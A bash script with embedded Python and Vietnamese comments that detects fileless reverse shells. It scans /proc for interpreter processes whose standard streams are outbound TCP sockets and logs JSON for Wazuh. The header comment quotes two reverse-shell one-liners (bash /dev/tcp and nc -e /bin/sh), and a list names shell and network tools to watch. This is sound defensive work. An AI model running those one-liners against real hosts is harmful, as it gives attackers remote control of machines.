#!/bin/bash
# Phát hiện reverse shell "fileless" (chạy trong bộ nhớ, không ghi ra đĩa nên YARA/FIM
# không thấy). Cứ vài giây quét /proc tìm tiến trình thông dịch (bash, python, nc, socat...)
# có stdin/stdout/stderr là MỘT SOCKET đang kết nối ra ngoài — dấu hiệu kinh điển của
# "bash -i >& /dev/tcp/host/port 0>&1" hay "nc host port -e /bin/sh".
# Ghi JSON (mỗi dòng một sự kiện) vào /var/log/revshell/revshell.json cho Wazuh agent đọc.
OUT=/var/log/revshell/revshell.json
INTERVAL="${REVSHELL_INTERVAL:-10}"
mkdir -p "$(dirname "$OUT")"

while true; do
  HOST="$(hostname)" python3 - "$OUT" <<'PY'
import os, sys, json, time, struct, socket, glob

out = sys.argv[1]
host = os.environ.get("HOST", "")
INTERP = {"bash","sh","dash","ash","zsh","ksh","python","python2","python3",
          "perl","php","ruby","nc","nc.traditional","ncat","socat","telnet"}
seen_path = "/run/revshell-seen"
try:
    seen = set(open(seen_path).read().split())
except OSError:
    seen = set()

def parse_tcp(path, v6=False):
    # inode -> (rem_ip, rem_port, state); chỉ lấy ESTABLISHED (01)
    m = {}
    try:
        lines = open(path).read().splitlines()[1:]
    except OSError:
        return m
    for ln in lines:
        f = ln.split()
        if len(f) < 10:
            continue
        rem, st, inode = f[2], f[3], f[9]
        if st != "01":
            continue
        iphex, porthex = rem.split(":")
        port = int(porthex, 16)
        if not v6:
            ip = socket.inet_ntoa(struct.pack("<I", int(iphex, 16)))
        else:
            b = bytes.fromhex(iphex)
            b = b"".join(b[i:i+4][::-1] for i in range(0, 16, 4))
            ip = socket.inet_ntop(socket.AF_INET6, b)
        m[inode] = (ip, port)
    return m

conns = {}
conns.update(parse_tcp("/proc/net/tcp"))
conns.update(parse_tcp("/proc/net/tcp6", v6=True))

def is_local(ip):
    return ip.startswith("127.") or ip in ("::1", "0.0.0.0", "::") or ip.startswith("::ffff:127.")

hits = []
for pid in glob.glob("/proc/[0-9]*"):
    try:
        comm = open(pid + "/comm").read().strip()
    except OSError:
        continue
    if comm not in INTERP:
        continue
    sock_inode = None
    for fd in ("0", "1", "2"):
        try:
            link = os.readlink(pid + "/fd/" + fd)
        except OSError:
            continue
        if link.startswith("socket:["):
            ino = link[8:-1]
            if ino in conns:
                sock_inode = ino
                break
    if not sock_inode:
        continue
    ip, port = conns[sock_inode]
    if is_local(ip):
        continue
    p = pid.split("/")[-1]
    key = p + ":" + sock_inode
    if key in seen:
        continue
    seen.add(key)
    try:
        cmdline = open(pid + "/cmdline").read().replace("\x00", " ").strip()
    except OSError:
        cmdline = comm
    try:
        import pwd
        user = pwd.getpwuid(os.stat(pid).st_uid).pw_name
    except (OSError, KeyError):
        user = None
    hits.append({
        "timestamp": time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime()),
        "program": "revshell", "host": host,
        "revshell": {"pid": int(p), "process": comm, "cmdline": cmdline[:300],
                     "dest_ip": ip, "dest_port": port, "user": user, "action": "detected"},
    })

if hits:
    with open(out, "a") as f:
        for h in hits:
            f.write(json.dumps(h) + "\n")
# giữ danh sách seen gọn (tránh phình vô hạn)
open(seen_path, "w").write(" ".join(list(seen)[-500:]))
PY
  sleep "$INTERVAL"
done
